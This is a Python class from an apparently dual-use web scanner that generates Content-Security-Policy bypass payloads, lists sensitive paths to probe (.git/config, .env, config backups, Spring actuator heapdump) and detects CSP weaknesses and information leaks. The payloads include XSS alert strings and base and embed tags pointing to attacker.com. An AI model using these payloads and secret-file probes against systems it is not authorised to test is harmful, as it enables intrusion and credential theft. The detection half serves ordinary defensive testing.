import re
from typing import Dict, List, Any


class CSPInfoDisclosureExploits:
    """CSP Bypass and Advanced Information Disclosure exploits."""

    def generate_csp_bypass_payloads(self, csp_header: str) -> List[Dict]:
        bypasses = []
        csp_lower = csp_header.lower()

        if 'unsafe-inline' in csp_lower:
            bypasses.append({'name': 'CSP unsafe-inline', 'payload': '<script>alert(1)</script>', 'severity': 'HIGH', 'type': 'csp_bypass'})

        if 'unsafe-eval' in csp_lower:
            bypasses.append({'name': 'CSP unsafe-eval', 'payload': '<script>eval("alert(1)")</script>', 'severity': 'HIGH', 'type': 'csp_bypass'})

        if '*' in csp_lower:
            bypasses.append({'name': 'CSP wildcard', 'payload': 'Load script from any domain', 'severity': 'HIGH', 'type': 'csp_bypass'})

        if 'strict-dynamic' in csp_lower:
            bypasses.append({'name': 'CSP strict-dynamic bypass', 'payload': 'Inject script that creates another script dynamically', 'severity': 'HIGH', 'type': 'csp_bypass'})

        if 'base-uri' not in csp_lower:
            bypasses.append({'name': 'CSP no base-uri', 'payload': '<base href="https://attacker.com/">', 'severity': 'MEDIUM', 'type': 'csp_bypass'})

        if 'object-src' not in csp_lower:
            bypasses.append({'name': 'CSP no object-src', 'payload': '<embed src="https://attacker.com/flash.swf">', 'severity': 'MEDIUM', 'type': 'csp_bypass'})

        if 'frame-ancestors' not in csp_lower:
            bypasses.append({'name': 'CSP no frame-ancestors', 'payload': 'Page can be iframed from any origin', 'severity': 'MEDIUM', 'type': 'csp_bypass'})

        return bypasses

    def generate_info_disclosure_paths(self) -> List[Dict]:
        return [
            {'path': '/.git/config', 'description': 'Git repository config', 'severity': 'HIGH'},
            {'path': '/.git/HEAD', 'description': 'Git HEAD reference', 'severity': 'HIGH'},
            {'path': '/.svn/entries', 'description': 'SVN repository', 'severity': 'HIGH'},
            {'path': '/.DS_Store', 'description': 'macOS directory listing', 'severity': 'MEDIUM'},
            {'path': '/composer.json', 'description': 'PHP dependencies', 'severity': 'MEDIUM'},
            {'path': '/package.json', 'description': 'Node.js dependencies', 'severity': 'MEDIUM'},
            {'path': '/Gemfile.lock', 'description': 'Ruby dependencies', 'severity': 'MEDIUM'},
            {'path': '/requirements.txt', 'description': 'Python dependencies', 'severity': 'MEDIUM'},
            {'path': '/.env', 'description': 'Environment variables', 'severity': 'CRITICAL'},
            {'path': '/.env.backup', 'description': 'Environment backup', 'severity': 'CRITICAL'},
            {'path': '/wp-config.php.bak', 'description': 'WordPress config backup', 'severity': 'CRITICAL'},
            {'path': '/web.config.bak', 'description': 'IIS config backup', 'severity': 'HIGH'},
            {'path': '/config.php.bak', 'description': 'PHP config backup', 'severity': 'HIGH'},
            {'path': '/debug', 'description': 'Debug endpoint', 'severity': 'HIGH'},
            {'path': '/actuator/env', 'description': 'Spring Boot environment', 'severity': 'CRITICAL'},
            {'path': '/actuator/heapdump', 'description': 'JVM heap dump', 'severity': 'CRITICAL'},
            {'path': '/server-status', 'description': 'Apache server status', 'severity': 'MEDIUM'},
            {'path': '/server-info', 'description': 'Apache server info', 'severity': 'MEDIUM'},
            {'path': '/.well-known/security.txt', 'description': 'Security contact', 'severity': 'LOW'},
            {'path': '/crossdomain.xml', 'description': 'Flash cross-domain policy', 'severity': 'MEDIUM'},
        ]

    def detect_csp_issues(self, csp_header: str) -> List[Dict]:
        findings = []
        if not csp_header:
            findings.append({'type': 'no_csp', 'severity': 'HIGH', 'detail': 'No Content-Security-Policy header', 'confidence': 0.9})
            return findings

        csp_lower = csp_header.lower()
        if 'unsafe-inline' in csp_lower:
            findings.append({'type': 'csp_unsafe_inline', 'severity': 'HIGH', 'detail': 'CSP allows unsafe-inline — XSS possible', 'confidence': 0.8})
        if 'unsafe-eval' in csp_lower:
            findings.append({'type': 'csp_unsafe_eval', 'severity': 'HIGH', 'detail': 'CSP allows unsafe-eval — code execution possible', 'confidence': 0.8})
        if csp_lower.strip() == '*':
            findings.append({'type': 'csp_wildcard', 'severity': 'HIGH', 'detail': 'CSP is wildcard (*) — no protection', 'confidence': 0.9})
        if 'data:' in csp_lower:
            findings.append({'type': 'csp_data_uri', 'severity': 'MEDIUM', 'detail': 'CSP allows data: URIs — potential XSS vector', 'confidence': 0.6})

        return findings

    def detect_info_disclosure(self, body: str, headers: Dict) -> List[Dict]:
        findings = []
        h = {k.lower(): v for k, v in headers.items()}

        # Server version
        server = h.get('server', '')
        if re.search(r'[\d.]+', server):
            findings.append({'type': 'server_version', 'severity': 'LOW', 'detail': f'Server version disclosed: {server}', 'confidence': 0.9})

        # X-Powered-By
        powered = h.get('x-powered-by', '')
        if powered:
            findings.append({'type': 'powered_by', 'severity': 'LOW', 'detail': f'Technology disclosed: {powered}', 'confidence': 0.9})

        # Stack traces
        trace_patterns = [
            r'traceback \(most recent call last\)',
            r'at \w+\.\w+\([\w.]+:\d+\)',
            r'server error in.*application',
            r'unhandled exception',
        ]
        for pattern in trace_patterns:
            if re.search(pattern, body, re.I):
                findings.append({'type': 'stack_trace', 'severity': 'MEDIUM', 'detail': 'Stack trace exposed in response', 'confidence': 0.8})
                break

        # Email addresses
        emails = re.findall(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}', body)
        if emails:
            findings.append({'type': 'email_leak', 'severity': 'LOW', 'detail': f'{len(emails)} email addresses exposed', 'confidence': 0.7})

        # Internal IPs
        ips = re.findall(r'(?:192\.168|10\.|172\.(?:1[6-9]|2[0-9]|3[01]))\.\d+\.\d+', body)
        if ips:
            findings.append({'type': 'internal_ip', 'severity': 'MEDIUM', 'detail': f'Internal IPs exposed: {list(set(ips))[:3]}', 'confidence': 0.8})

        return findings
